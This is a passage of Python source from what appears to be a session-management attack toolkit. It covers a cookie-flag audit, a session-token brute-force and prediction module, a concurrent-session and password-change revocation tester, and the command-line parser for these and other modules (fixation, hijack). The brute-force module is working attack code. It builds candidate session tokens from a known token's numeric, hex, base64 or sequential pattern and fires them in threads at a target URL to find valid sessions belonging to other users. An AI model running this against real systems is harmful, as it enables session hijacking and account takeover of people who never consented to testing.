    print(f"{C.G}[+] Found {len(raw_set_cookies)} Set-Cookie header(s){C.X}")

    is_https = args.url.startswith("https://")

    # ── Analyze each cookie ──────────────────────────────────────
    for idx, raw_cookie in enumerate(raw_set_cookies):
        parts = [p.strip() for p in raw_cookie.split(";")]
        if "=" not in parts[0]:
            continue

        name, value = parts[0].split("=", 1)
        name = name.strip()
        value = value.strip()

        print(f"\n{C.W}[*] Cookie #{idx+1}: {name}={value[:40]}{'...' if len(value)>40 else ''}{C.X}")

        attrs = {}
        for p in parts[1:]:
            p = p.strip()
            if "=" in p:
                ak, av = p.split("=", 1)
                attrs[ak.strip().lower()] = av.strip()
            elif p:
                attrs[p.lower()] = True

        cookie_findings = []
        score = 100  # Start at 100, deduct for issues

        # Check Secure flag
        has_secure = "secure" in attrs
        if not has_secure:
            sev = "high" if name.lower() in ("session_id", "sessionid", "sid", "token") else "medium"
            f_entry = {
                "severity": sev,
                "title": f"Missing Secure Flag: {name}",
                "detail": "Cookie transmitted over unencrypted connections",
            }
            findings.append(f_entry)
            cookie_findings.append(f_entry)
            print_finding(sev, f_entry["title"], f_entry["detail"])
            score -= 20

        # Check HttpOnly flag
        has_httponly = "httponly" in attrs
        if not has_httponly:
            sev = "high" if name.lower() in ("session_id", "sessionid", "sid", "token") else "medium"
            f_entry = {
                "severity": sev,
                "title": f"Missing HttpOnly Flag: {name}",
                "detail": "Cookie accessible via JavaScript (XSS risk)",
            }
            findings.append(f_entry)
            cookie_findings.append(f_entry)
            print_finding(sev, f_entry["title"], f_entry["detail"])
            score -= 20

        # Check SameSite attribute
        samesite = attrs.get("samesite", None)
        if not samesite:
            f_entry = {
                "severity": "medium",
                "title": f"Missing SameSite Attribute: {name}",
                "detail": "Cookie vulnerable to CSRF attacks",
            }
            findings.append(f_entry)
            cookie_findings.append(f_entry)
            print_finding("medium", f_entry["title"], f_entry["detail"])
            score -= 15
        elif str(samesite).lower() == "none" and not has_secure:
            f_entry = {
                "severity": "high",
                "title": f"SameSite=None Without Secure: {name}",
                "detail": "SameSite=None requires Secure flag",
            }
            findings.append(f_entry)
            cookie_findings.append(f_entry)
            print_finding("high", f_entry["title"], f_entry["detail"])
            score -= 15

        # Check Domain scope
        domain = attrs.get("domain")
        if domain:
            if domain.startswith("."):
                f_entry = {
                    "severity": "low",
                    "title": f"Broad Domain Scope: {name}",
                    "detail": f"Cookie scoped to '{domain}' — includes all subdomains",
                }
                findings.append(f_entry)
                cookie_findings.append(f_entry)
                print_finding("low", f_entry["title"], f_entry["detail"])
                score -= 5

        # Check Path restrictions
        path = attrs.get("path", "/")
        if path == "/":
            f_entry = {
                "severity": "low",
                "title": f"Unrestricted Path: {name}",
                "detail": "Cookie sent on all paths (path=/)",
            }
            findings.append(f_entry)
            cookie_findings.append(f_entry)
            print_finding("low", f_entry["title"], f_entry["detail"])
            score -= 5

        # Check __Host- and __Secure- prefixes
        if name.startswith("__Host-"):
            if not has_secure or domain or path != "/":
                f_entry = {
                    "severity": "high",
                    "title": f"Invalid __Host- Prefix: {name}",
                    "detail": "__Host- cookies must have Secure, no Domain, and Path=/",
                }
                findings.append(f_entry)
                cookie_findings.append(f_entry)
                print_finding("high", f_entry["title"], f_entry["detail"])
                score -= 20
        elif name.startswith("__Secure-"):
            if not has_secure:
                f_entry = {
                    "severity": "high",
                    "title": f"Invalid __Secure- Prefix: {name}",
                    "detail": "__Secure- cookies must have Secure flag",
                }
                findings.append(f_entry)
                cookie_findings.append(f_entry)
                print_finding("high", f_entry["title"], f_entry["detail"])
                score -= 20
        else:
            # No cookie prefix
            if name.lower() in ("session_id", "sessionid", "sid", "token"):
                f_entry = {
                    "severity": "low",
                    "title": f"No Cookie Prefix: {name}",
                    "detail": "Recommend using __Host- or __Secure- prefix for session cookies",
                }
                findings.append(f_entry)
                cookie_findings.append(f_entry)
                print_finding("low", f_entry["title"], f_entry["detail"])
                score -= 5

        # Check Expires/Max-Age
        has_expiry = "expires" in attrs or "max-age" in attrs
        if not has_expiry and name.lower() in ("session_id", "sessionid", "sid"):
            print_finding("info", f"Session cookie (no Expires/Max-Age): {name}",
                         "Deleted when browser closes — acceptable for session cookies")

        # Rating
        score = max(0, score)
        if score >= 80:
            rating = "GOOD"
            rc = C.G
        elif score >= 50:
            rating = "FAIR"
            rc = C.Y
        else:
            rating = "POOR"
            rc = C.R

        print(f"    {rc}Security Score: {score}/100 ({rating}){C.X}")

        results["cookies"].append({
            "name": name,
            "value": value[:20] + "...",
            "secure": has_secure,
            "httponly": has_httponly,
            "samesite": samesite,
            "domain": domain,
            "path": path,
            "score": score,
            "rating": rating,
            "issues": len(cookie_findings),
        })

    results["findings"] = findings
    hi = sum(1 for f in findings if f["severity"] in ("critical", "high"))
    med = sum(1 for f in findings if f["severity"] == "medium")
    lo = sum(1 for f in findings if f["severity"] == "low")
    print(f"\n{C.W}[*] Cookie Audit Summary: {C.R}{hi} high{C.W}, {C.Y}{med} medium{C.W}, {C.B}{lo} low{C.X}")
    save_output(results, args.output)
    return results


# ======================================================================
# MODULE 6: Session Token Brute-Force / Prediction
# ======================================================================

def cmd_bruteforce(args):
    print(f"\n{C.B}[*] Module: Session Token Brute-Force / Prediction{C.X}")
    print(f"{C.D}    Target: {args.url}{C.X}")
    print(f"{C.D}    Pattern: {args.pattern}{C.X}")

    cookies = parse_cookies(args.cookies)
    headers = parse_headers(args.headers)
    findings = []
    results = {"module": "bruteforce", "target": args.url, "tests": [], "findings": [],
               "valid_tokens": []}

    session_cookie = args.session_cookie or "session_id"

    # ── Decode known token to understand structure ───────────────
    known = args.known_token
    if known:
        print(f"\n{C.Y}[*] Analyzing known token: {known[:50]}...{C.X}")
        try:
            decoded = base64.b64decode(known + "==").decode("utf-8", errors="ignore")
            print(f"    Decoded (base64): {decoded}")
        except Exception:
            decoded = None
            print(f"    Not valid base64")
    else:
        decoded = None

    # ── Generate candidate tokens ────────────────────────────────
    print(f"\n{C.Y}[*] Generating candidate tokens (pattern={args.pattern})...{C.X}")
    candidates = []

    if args.pattern == "numeric":
        if known and known.isdigit():
            base = int(known)
            for offset in range(-args.range_size, args.range_size + 1):
                candidates.append(str(base + offset))
        else:
            for i in range(1, args.range_size * 2 + 1):
                candidates.append(str(i))

    elif args.pattern == "hex":
        if known and all(c in string.hexdigits for c in known):
            base = int(known, 16)
            for offset in range(-args.range_size, args.range_size + 1):
                candidates.append(format(base + offset, 'x').zfill(len(known)))
        else:
            for i in range(1, args.range_size * 2 + 1):
                candidates.append(format(i, 'x').zfill(32))

    elif args.pattern == "base64":
        if decoded:
            # Parse structure like "user:counter:timestamp"
            parts = decoded.split(":")
            if len(parts) >= 2:
                try:
                    counter_idx = None
                    ts_idx = None
                    for idx, p in enumerate(parts):
                        if p.isdigit():
                            val = int(p)
                            if val > 1_000_000_000:
                                ts_idx = idx
                            else:
                                counter_idx = idx

                    if counter_idx is not None:
                        counter_val = int(parts[counter_idx])
                        for offset in range(-args.range_size, args.range_size + 1):
                            new_parts = list(parts)
                            new_parts[counter_idx] = str(counter_val + offset)
                            if ts_idx is not None:
                                # Try a few timestamp values too
                                for ts_off in range(-2, 3):
                                    new_parts2 = list(new_parts)
                                    new_parts2[ts_idx] = str(int(parts[ts_idx]) + ts_off)
                                    raw = ":".join(new_parts2)
                                    candidates.append(base64.b64encode(raw.encode()).decode())
                            else:
                                raw = ":".join(new_parts)
                                candidates.append(base64.b64encode(raw.encode()).decode())
                    else:
                        print(f"{C.Y}    Could not identify counter in decoded token{C.X}")
                except (ValueError, IndexError) as e:
                    print(f"{C.Y}    Parse error: {e}{C.X}")
        if not candidates:
            # Generate generic base64 tokens
            for i in range(1, args.range_size * 2 + 1):
                for user in ["user1", "user2", "admin"]:
                    ts = int(time.time())
                    raw = f"{user}:{i}:{ts}"
                    candidates.append(base64.b64encode(raw.encode()).decode())

    elif args.pattern == "sequential":
        if known:
            # Find the numeric part and iterate
            nums = re.findall(r'\d+', known)
            if nums:
                last_num = nums[-1]
                base_val = int(last_num)
                prefix = known[:known.rfind(last_num)]
                suffix = known[known.rfind(last_num) + len(last_num):]
                for offset in range(-args.range_size, args.range_size + 1):
                    new_num = str(base_val + offset).zfill(len(last_num))
                    candidates.append(prefix + new_num + suffix)

    # Remove duplicates and the known token
    candidates = list(dict.fromkeys(candidates))
    if known and known in candidates:
        candidates.remove(known)

    print(f"{C.G}[+] Generated {len(candidates)} candidate tokens{C.X}")

    if not candidates:
        print(f"{C.R}[!] No candidates generated. Provide --known-token or adjust --pattern.{C.X}")
        return results

    # ── Test candidates ──────────────────────────────────────────
    print(f"\n{C.Y}[*] Testing candidates against {args.url}...{C.X}")
    valid_found = []
    tested = 0
    lock = threading.Lock()
    stop_event = threading.Event()

    def test_token(token):
        nonlocal tested
        if stop_event.is_set():
            return
        s = build_session(cookies=cookies, headers=headers, proxy=args.proxy)
        s.cookies.set(session_cookie, token)
        try:
            resp = s.get(args.url, timeout=args.timeout)
            success = detect_success(resp)
            with lock:
                tested += 1
                if success:
                    valid_found.append(token)
                    loot = extract_cookies(resp)
                    print(f"\n{C.G}[+] VALID TOKEN FOUND: {token[:60]}{C.X}")
                    print_loot(loot, "Brute-Force Hit")
                if tested % 50 == 0:
                    print(f"    Tested {tested}/{len(candidates)}...", end="\r")
            time.sleep(1.0 / args.rate)
        except Exception as e:
            if args.verbose:
                print(f"{C.D}    Error testing {token[:30]}: {e}{C.X}")

    batch_size = args.threads
    for i in range(0, len(candidates), batch_size):
        if stop_event.is_set():
            break
        batch = candidates[i:i + batch_size]
        threads = []
        for token in batch:
            t = threading.Thread(target=test_token, args=(token,))
            threads.append(t)
            t.start()
        for t in threads:
            t.join(timeout=args.timeout + 5)

    results["valid_tokens"] = valid_found
    results["tested"] = tested

    if valid_found:
        finding = {
            "severity": "critical",
            "title": f"Predicted {len(valid_found)} Valid Session Token(s)",
            "detail": f"Brute-forced {len(valid_found)} valid tokens out of {tested} attempts",
        }
        findings.append(finding)
        print_finding("critical", finding["title"], finding["detail"])
    else:
        print_finding("info", f"No valid tokens found in {tested} attempts")

    results["findings"] = findings
    print(f"\n{C.W}[*] Brute-Force Summary: {tested} tested, {len(valid_found)} valid{C.X}")
    save_output(results, args.output)
    return results


# ======================================================================
# MODULE 7: Concurrent Session Testing
# ======================================================================

def cmd_concurrent(args):
    print(f"\n{C.B}[*] Module: Concurrent Session Testing{C.X}")
    print(f"{C.D}    Target: {args.url}{C.X}")
    print(f"{C.D}    Sessions to create: {args.sessions}{C.X}")

    cookies = parse_cookies(args.cookies)
    headers = parse_headers(args.headers)
    findings = []
    results = {"module": "concurrent", "target": args.url, "tests": [], "findings": []}

    login_url = args.login_url or args.url.replace("/dashboard", "/login")

    # ── Test 1: Create multiple concurrent sessions ──────────────
    print(f"\n{C.Y}[*] Test 1: Creating {args.sessions} concurrent sessions{C.X}")
    session_tokens = []

    for i in range(args.sessions):
        s = build_session(cookies=cookies, headers=headers, proxy=args.proxy)
        resp, sid = do_login(s, login_url, args.username, args.password)
        if sid:
            session_tokens.append(sid)
            print(f"    Session {i+1}: {sid[:40]}...")
        else:
            print(f"    Session {i+1}: {C.R}Failed{C.X}")

    test1 = {"name": "multiple_sessions", "created": len(session_tokens),
             "requested": args.sessions}

    if len(session_tokens) == args.sessions:
        print(f"{C.G}[+] Successfully created all {args.sessions} sessions{C.X}")
    else:
        print(f"{C.Y}[!] Only created {len(session_tokens)}/{args.sessions} sessions{C.X}")
    results["tests"].append(test1)

    # ── Test 2: Verify all sessions are still valid ──────────────
    print(f"\n{C.Y}[*] Test 2: Verifying all sessions are still active{C.X}")
    valid_sessions = []

    for i, sid in enumerate(session_tokens):
        s = build_session(proxy=args.proxy)
        s.cookies.set("session_id", sid)
        resp = s.get(args.url)
        valid = detect_success(resp)
        valid_sessions.append({"index": i, "sid": sid[:30], "valid": valid})
        status = f"{C.G}VALID{C.X}" if valid else f"{C.R}INVALID{C.X}"
        print(f"    Session {i+1}: {status}")

    active_count = sum(1 for v in valid_sessions if v["valid"])
    test2 = {"name": "all_sessions_valid", "active": active_count, "total": len(session_tokens)}

    if active_count == len(session_tokens):
        finding = {
            "severity": "medium",
            "title": "Unlimited Concurrent Sessions",
            "detail": f"All {active_count} concurrent sessions remain active — no session limit enforced",
        }
        findings.append(finding)
        print_finding("medium", finding["title"], finding["detail"])
    elif active_count > 1:
        print_finding("low", f"Multiple concurrent sessions allowed ({active_count})")
    else:
        print_finding("info", "Only one session allowed at a time — previous sessions invalidated")
    results["tests"].append(test2)

    # ── Test 3: Password change session revocation ───────────────
    print(f"\n{C.Y}[*] Test 3: Session revocation on password change{C.X}")
    if len(session_tokens) >= 2:
        # Use first session to change password
        change_url = login_url.replace("/login", "/change-password")
        s_change = build_session(proxy=args.proxy)
        s_change.cookies.set("session_id", session_tokens[0])
        new_pass = "changed_pass_test_123"
        change_resp = s_change.post(change_url, json={"new_password": new_pass})
        change_success = detect_success(change_resp)
        print(f"    Password change: {'Success' if change_success else 'Failed'} ({change_resp.status_code})")

        if change_success:
            # Check if other sessions are still valid
            other_valid = 0
            for sid in session_tokens[1:]:
                s_test = build_session(proxy=args.proxy)
                s_test.cookies.set("session_id", sid)
                resp = s_test.get(args.url)
                if detect_success(resp):
                    other_valid += 1

            test3 = {"name": "password_change_revocation", "other_sessions_still_valid": other_valid,
                     "other_sessions": len(session_tokens) - 1}

            if other_valid > 0:
                finding = {
                    "severity": "high",
                    "title": "Sessions Not Revoked on Password Change",
                    "detail": f"{other_valid} other sessions still active after password change",
                }
                findings.append(finding)
                print_finding("high", finding["title"], finding["detail"])
            else:
                print_finding("info", "All other sessions revoked on password change")
            results["tests"].append(test3)

            # Restore original password
            s_restore = build_session(proxy=args.proxy)
            restore_resp, _ = do_login(s_restore, login_url, args.username, new_pass)
            if detect_success(restore_resp):
                restore_sid = s_restore.cookies.get("session_id") or extract_cookies(restore_resp).get("session_id")
                if restore_sid:
                    s_r2 = build_session(proxy=args.proxy)
                    s_r2.cookies.set("session_id", restore_sid)
                    s_r2.post(change_url, json={"new_password": args.password})
                    print(f"    {C.D}Password restored{C.X}")
    else:
        print(f"    {C.D}Not enough sessions for this test{C.X}")

    # ── Test 4: Admin forced-logout simulation ───────────────────
    print(f"\n{C.Y}[*] Test 4: Session invalidation via logout from one session{C.X}")
    if len(session_tokens) >= 2:
        logout_url = login_url.replace("/login", "/logout")
        s_lo = build_session(proxy=args.proxy)
        s_lo.cookies.set("session_id", session_tokens[0])
        s_lo.post(logout_url)
        print(f"    Logged out session 1")

        # Check if other sessions are affected
        unaffected = 0
        for sid in session_tokens[1:]:
            s_check = build_session(proxy=args.proxy)
            s_check.cookies.set("session_id", sid)
            resp = s_check.get(args.url)
            if detect_success(resp):
                unaffected += 1

        test4 = {"name": "logout_cross_session", "other_unaffected": unaffected}

        if unaffected == len(session_tokens) - 1:
            print_finding("info", "Logout only affects the logged-out session (expected)",
                         f"{unaffected} other sessions unaffected")
        elif unaffected < len(session_tokens) - 1:
            print_finding("info", "Some sessions affected by logout of another session")
        results["tests"].append(test4)

    # ── Test 5: Unique token verification ────────────────────────
    print(f"\n{C.Y}[*] Test 5: Token uniqueness verification{C.X}")
    unique_tokens = set(session_tokens)
    test5 = {"name": "token_uniqueness", "total": len(session_tokens),
             "unique": len(unique_tokens)}

    if len(unique_tokens) < len(session_tokens):
        finding = {
            "severity": "critical",
            "title": "Duplicate Session Tokens Generated",
            "detail": f"Only {len(unique_tokens)} unique tokens for {len(session_tokens)} sessions",
        }
        findings.append(finding)
        print_finding("critical", finding["title"], finding["detail"])
    else:
        print_finding("info", f"All {len(session_tokens)} tokens are unique")
    results["tests"].append(test5)

    results["findings"] = findings
    crit = sum(1 for f in findings if f["severity"] == "critical")
    hi = sum(1 for f in findings if f["severity"] in ("high",))
    med = sum(1 for f in findings if f["severity"] == "medium")
    print(f"\n{C.W}[*] Concurrent Summary: {C.R}{crit} critical{C.W}, {C.R}{hi} high{C.W}, {C.Y}{med} medium{C.X}")
    save_output(results, args.output)
    return results


# ======================================================================
# Argument Parser
# ======================================================================

def main():
    print(BANNER)

    parser = argparse.ArgumentParser(
        description="Session Management Attack Toolkit v1.0",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    sub = parser.add_subparsers(dest="module", help="Attack module")

    # ── Common arguments function ────────────────────────────────
    def add_common(p):
        p.add_argument("--url", required=True, help="Target URL")
        p.add_argument("--cookies", default="", help="Cookies (key=val; key2=val2)")
        p.add_argument("--headers", nargs="*", help="Extra headers (Key: Value)")
        p.add_argument("--proxy", help="HTTP proxy (http://127.0.0.1:8080)")
        p.add_argument("--timeout", type=int, default=15, help="Request timeout in seconds")
        p.add_argument("--verbose", action="store_true", help="Verbose output")
        p.add_argument("--output", help="Save JSON results to file")

    def add_login(p):
        p.add_argument("--username", default="user1", help="Login username")
        p.add_argument("--password", default="pass1", help="Login password")

    # ── fixation ─────────────────────────────────────────────────
    p_fix = sub.add_parser("fixation", help="Session fixation testing")
    add_common(p_fix)
    add_login(p_fix)
    p_fix.set_defaults(func=cmd_fixation)

    # ── hijack ───────────────────────────────────────────────────
    p_hij = sub.add_parser("hijack", help="Session hijack simulation")
    add_common(p_hij)
    p_hij.add_argument("--session-cookie", default="session_id",
                       help="Name of the session cookie")
    p_hij.set_defaults(func=cmd_hijack)

    # ── entropy ──────────────────────────────────────────────────
    p_ent = sub.add_parser("entropy", help="Session token entropy analysis")
    add_common(p_ent)
    add_login(p_ent)
    p_ent.add_argument("--samples", type=int, default=20, help="Number of tokens to collect")
    p_ent.add_argument("--delay", type=float, default=0.1, help="Delay between token requests")
    p_ent.set_defaults(func=cmd_entropy)

    # ── expiry ───────────────────────────────────────────────────
    p_exp = sub.add_parser("expiry", help="Session expiration testing")
    add_common(p_exp)
    add_login(p_exp)
    p_exp.add_argument("--login-url", help="Login endpoint URL")
    p_exp.add_argument("--idle-wait", type=int, default=5,
                       help="Seconds to wait for idle timeout test")
    p_exp.set_defaults(func=cmd_expiry)

    # ── cookiecheck ──────────────────────────────────────────────
    p_cc = sub.add_parser("cookiecheck", help="Cookie security audit")
    add_common(p_cc)
    add_login(p_cc)
    p_cc.set_defaults(func=cmd_cookiecheck)

    # ── bruteforce ───────────────────────────────────────────────
    p_bf = sub.add_parser("bruteforce", help="Session token brute-force/prediction")
    add_common(p_bf)
    p_bf.add_argument("--known-token", help="Known valid token to analyze pattern")
    p_bf.add_argument("--session-cookie", default="session_id",
                      help="Name of the session cookie")
    p_bf.add_argument("--pattern", choices=["numeric", "hex", "base64", "sequential"],
                      default="base64", help="Token pattern type")
    p_bf.add_argument("--range-size", type=int, default=20,
                      help="Range of tokens to generate around known value")
    p_bf.add_argument("--rate", type=float, default=10.0,
                      help="Max requests per second")
    p_bf.add_argument("--threads", type=int, default=5,
                      help="Number of concurrent threads")
    p_bf.set_defaults(func=cmd_bruteforce)

    # ── concurrent ───────────────────────────────────────────────
    p_conc = sub.add_parser("concurrent", help="Concurrent session testing")
    add_common(p_conc)
    add_login(p_conc)
    p_conc.add_argument("--login-url", help="Login endpoint URL")
    p_conc.add_argument("--sessions", type=int, default=5,
                        help="Number of concurrent sessions to create")
    p_conc.set_defaults(func=cmd_concurrent)

    args = parser.parse_args()
    if not args.module:
        parser.print_help()
        sys.exit(1)

    args.func(args)


if __name__ == "__main__":
    main()
